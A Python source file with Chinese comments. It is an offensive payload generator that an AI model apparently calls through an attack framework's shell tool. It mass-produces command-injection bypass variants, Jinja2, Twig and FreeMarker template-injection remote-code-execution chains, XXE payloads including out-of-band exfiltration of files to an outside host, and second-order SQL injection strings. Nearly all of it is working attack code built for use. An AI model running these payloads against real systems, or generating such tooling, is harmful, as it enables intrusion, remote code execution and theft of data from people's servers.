#!/usr/bin/env python3
"""payload 变形生成器（计划926 六·4）：临场弹药确定性生成，零 AI 零网络。

补短板：模型临场手拼 payload 只会一条路（cmdi 永远 ;id、ssti 永远 {{7*7}}），
编码×闭合×绕过的组合矩阵靠人记不住——本件表驱动展开，模型经 attack.py shell
工具 `python3 payload_gen.py <档> [--参数]` 直调，输出可直接复制的弹药清单。

四档：
  cmdi   分隔符×绕过变体矩阵（--cmd id 指令，--sep url 编码风格）
  ssti   探测阶 + 引擎 RCE 阶梯（--engine jinja2/twig/freemarker/auto，--cmd RCE 指令）
  xxe    file/oob/b64/expect 四模式（--file 目标文件，--oob 外带回连域）
  sqli2  二次注入档：存储点 payload + 触发点对拍（--mark admin 目标账号）
         与 attack.py second-order hint 链互补（hint 管"何时"，本档管"弹药"）
"""
import base64
import sys

USAGE = """用法: python3 payload_gen.py <cmdi|ssti|xxe|sqli2|list> [--参数]
  cmdi  --cmd id --sep raw|url      分隔符×绕过矩阵
  ssti  --engine auto --cmd id      探测+RCE 阶梯
  xxe   --file /etc/passwd --oob x.oast.me
  sqli2 --mark admin                存储 payload + 触发对拍"""


# ---------- cmdi：分隔符 × 绕过变体（笛卡尔积，弱到强排序） ----------
def cmdi(cmd="id", sep="raw"):
    seps = [";", "|", "||", "&&", "\n", "%0a", "%0d%0a", "`", "$()"]
    if sep == "url":
        seps = ["%3b", "%7c", "%7c%7c", "%26%26", "%0a", "%0d%0a", "%60"]
    # 变体：正文变换（对分隔符正交）——空格绕过/编码壳/字符切割
    def bodies():
        yield "明文", cmd
        sp = cmd.split(" ")
        if len(sp) > 1:  # 带参指令才需要空格绕过
            yield "${IFS}", sp[0] + "${IFS}" + "${IFS}".join(sp[1:])
            yield "$IFS$9", sp[0] + "$IFS$9" + "$IFS$9".join(sp[1:])
        yield "base64壳", f"$(echo {base64.b64encode(cmd.encode()).decode()}|base64 -d)"
        yield "hex壳", "$(" + "".join(f"\\x{b:02x}" for b in cmd.encode()) + ")"
        yield "引号切割", "'".join(cmd)  # i'd → 拼回 id
        yield "反斜杠切割", "\\".join(cmd)
    out = []
    for vname, body in bodies():
        for s in seps:
            if s == "$()":
                out.append((f"{vname}×命令替换", f"$({body})"))
            elif s == "`":
                out.append((f"{vname}×反引号", f"`{body}`"))
            else:
                out.append((f"{vname}×{s.strip() or '换行'}", f"{s}{body}" if s.startswith(("%", "\n")) else f"x{s}{body}"))
    return out


# ---------- ssti：探测阶 + 引擎 RCE 阶梯 ----------
def ssti(engine="auto", cmd="id"):
    out = [("探测·通杀", p) for p in
           ("{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "{{7*'7'}}", "*{7*7}", "{7*7}", "{{7*7-1}}")]
    out += [("探测·Jinja2 特征", "{{7*'7'}}→7777777（Twig=49）"), ("探测·blind 布尔", "{{7*7}}响应差=注入点在")]
    def jinja():
        return [(k, v.replace("CMD", cmd)) for k, v in (
            ("Jinja2·config链", "{{config.__class__.__init__.__globals__['os'].popen('CMD').read()}}"),
            ("Jinja2·lipsum", "{{lipsum.__globals__['os'].popen('CMD').read()}}"),
            ("Jinja2·cycler", "{{cycler.__init__.__globals__.os.popen('CMD').read()}}"),
            ("Jinja2·url_for", "{{url_for.__globals__['__builtins__']['__import__']('os').popen('CMD').read()}}"),
            ("Jinja2·attr绕过", "{{()|attr('\\x5f\\x5fclass\\x5f\\x5f')|attr('\\x5f\\x5fmro\\x5f\\x5f')[1]|attr('\\x5f\\x5fsubclasses\\x5f\\x5f')()}}"),
            ("Jinja2·join拼接", "{{('os','popen')|join}}"),
        )]
    def twig():
        return [(k, v.replace("CMD", cmd)) for k, v in (
            ("Twig·filter", "{{['CMD']|filter('system')}}"),
            ("Twig·callback", "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('CMD')}}"),
        )]
    def freemarker():
        return [(k, v.replace("CMD", cmd)) for k, v in (
            ("FM·Execute", '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("CMD")}'),
            ("FM·ObjectConstructor", '<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>${ob("java.lang.ProcessBuilder",["CMD"]).start()}'),
        )]
    table = {"jinja2": jinja, "twig": twig, "freemarker": freemarker, "auto": lambda: jinja() + twig() + freemarker()}
    return out + table.get(engine, table["auto"])()


# ---------- xxe：file/oob/b64/expect 四模式 ----------
def xxe(file="/etc/passwd", oob="x.oast.me"):
    return [
        ("file 直读", f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file://{file}">]><r>&x;</r>'),
        ("PHP filter b64（绕 WAF）", f'<!ENTITY x SYSTEM "php://filter/read/convert.base64-encode/resource={file}">'),
        ("OOB 参数实体", f'<!ENTITY %% remote SYSTEM "http://{oob}/ev.dtd">%remote;'),
        ("OOB 外带 dtd（部署在 {oob}）", f'<!ENTITY %% file SYSTEM "file://{file}"><!ENTITY %% eval "<!ENTITY &#x25; exfil SYSTEM \'http://{oob}/?d=%%file;\'>">%%eval;%%exfil;'),
        ("expect RCE（PHP 需模块）", '<!ENTITY x SYSTEM "expect://id">'),
        ("内网探测", '<!ENTITY x SYSTEM "http://127.0.0.1:80/">'),
    ]


# ---------- sqli2：二次注入（存储点武器化 + 触发点对拍） ----------
def sqli2(mark="admin"):
    return [
        ("存·改密截断（经典 UPDATE）", f"{mark}'-- -"),
        ("存·注释变体", f"{mark}'#"),
        ("存·布尔对拍真", f"{mark}' AND 1=1-- -"),
        ("存·布尔对拍假", f"{mark}' AND 1=2-- -"),
        ("存·UNION 摸列", f"{mark}' UNION SELECT 1,2,3-- -"),
        ("存·报差探闭合", f"{mark}' AND '1'='1"),
        ("存·双引号闭合", f'{mark}"-- -'),
        ("存·括号闭合", f"{mark}'))-- -"),
        ("触·登录框注入", f"' OR username='{mark}'-- -"),
        ("触·报错取版本", f"{mark}' AND extractvalue(1,concat(0x7e,version()))-- -"),
        ("触·改密语句面", f"注册 {mark}'-- - 后走改密 → UPDATE ... WHERE username='{mark}'-- -' 吃掉后续条件"),
    ]


if __name__ == "__main__":
    argv = sys.argv[1:]
    if not argv or argv[0] in ("list", "-h", "--help", "--self-test"):
        if argv and argv[0] == "--self-test":
            assert len(cmdi()) >= 40, len(cmdi())
            assert any("popen" in p for _, p in ssti("jinja2")) and len(ssti()) > len(ssti("jinja2"))
            assert any("ev.dtd" in p for _, p in xxe()) and any("base64" in p for _, p in xxe())
            assert any("-- -" in p for _, p in sqli2()) and any("root'-- -" in p for _, p in sqli2("root"))
            assert any(t.startswith("明文") for t, _ in cmdi()) and any(
                t.startswith("base64壳") and "$(echo" in p for t, p in cmdi())
            print(f"payload_gen smoke OK: cmdi {len(cmdi())} / ssti {len(ssti())} / xxe {len(xxe())} / sqli2 {len(sqli2())}")
            sys.exit(0)
        print(USAGE)
        sys.exit(0)
    def opt(*names, default=None):
        for i, a in enumerate(argv):
            if a in names and i + 1 < len(argv):
                return argv[i + 1]
        return default
    mode, rows = argv[0], []
    if mode == "cmdi":
        rows = cmdi(opt("--cmd", default="id"), opt("--sep", default="raw"))
    elif mode == "ssti":
        rows = ssti(opt("--engine", default="auto"), opt("--cmd", default="id"))
    elif mode == "xxe":
        rows = xxe(opt("--file", default="/etc/passwd"), opt("--oob", default="x.oast.me"))
    elif mode == "sqli2":
        rows = sqli2(opt("--mark", default="admin"))
    else:
        sys.exit(f"未知档 {mode}\n{USAGE}")
    if "--self-test" in argv:
        assert len(cmdi()) >= 40, len(cmdi())
        assert any("popen" in p for _, p in ssti("jinja2")) and len(ssti()) > len(ssti("jinja2"))
        assert any("ev.dtd" in p for _, p in xxe()) and any("base64" in p for _, p in xxe())
        assert any("-- -" in p for _, p in sqli2()) and any("admin" in p for _, p in sqli2("root"))
        assert "明文" in dict(cmdi()) and "$(echo" in dict(cmdi())["base64壳"]
        print(f"payload_gen smoke OK: cmdi {len(cmdi())} / ssti {len(ssti())} / xxe {len(xxe())} / sqli2 {len(sqli2())}")
        sys.exit(0)
    for tag, p in rows:
        print(f"# {tag}\n{p}")
